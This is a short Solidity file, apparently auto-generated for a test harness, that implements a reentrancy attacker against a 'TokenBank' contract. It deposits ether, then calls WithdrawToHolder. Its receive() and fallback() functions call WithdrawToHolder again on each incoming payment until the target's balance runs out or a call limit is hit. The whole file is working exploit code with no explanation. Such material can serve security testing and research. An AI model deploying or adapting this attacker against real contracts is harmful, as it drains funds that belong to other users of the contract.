// SPDX-License-Identifier: MIT
// Auto-generated Attacker for TokenBank
// Pattern: token_bank
pragma solidity ^0.8.20;

interface ITokenBank {
    function Deposit() external payable;
    function WithdrawToHolder(address payable _addr, uint256 _wei) external payable;
    function initTokenBank() external;
    function Holders(address) external view returns (uint256);
}

contract TokenBank_Attacker {
    ITokenBank public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = ITokenBank(_target);
        maxAttacks = _maxAttacks;
    }

    /// @notice テスト側で vm.store により owner 設定済みの前提
    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.Deposit{value: amount}();
    }

    function triggerAttack() external {
        target.WithdrawToHolder(payable(address(this)), attackAmount);
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.Deposit{value: msg.value}();
        target.WithdrawToHolder(payable(address(this)), attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.WithdrawToHolder(payable(address(this)), attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.WithdrawToHolder(payable(address(this)), attackAmount);
        }
    }
}
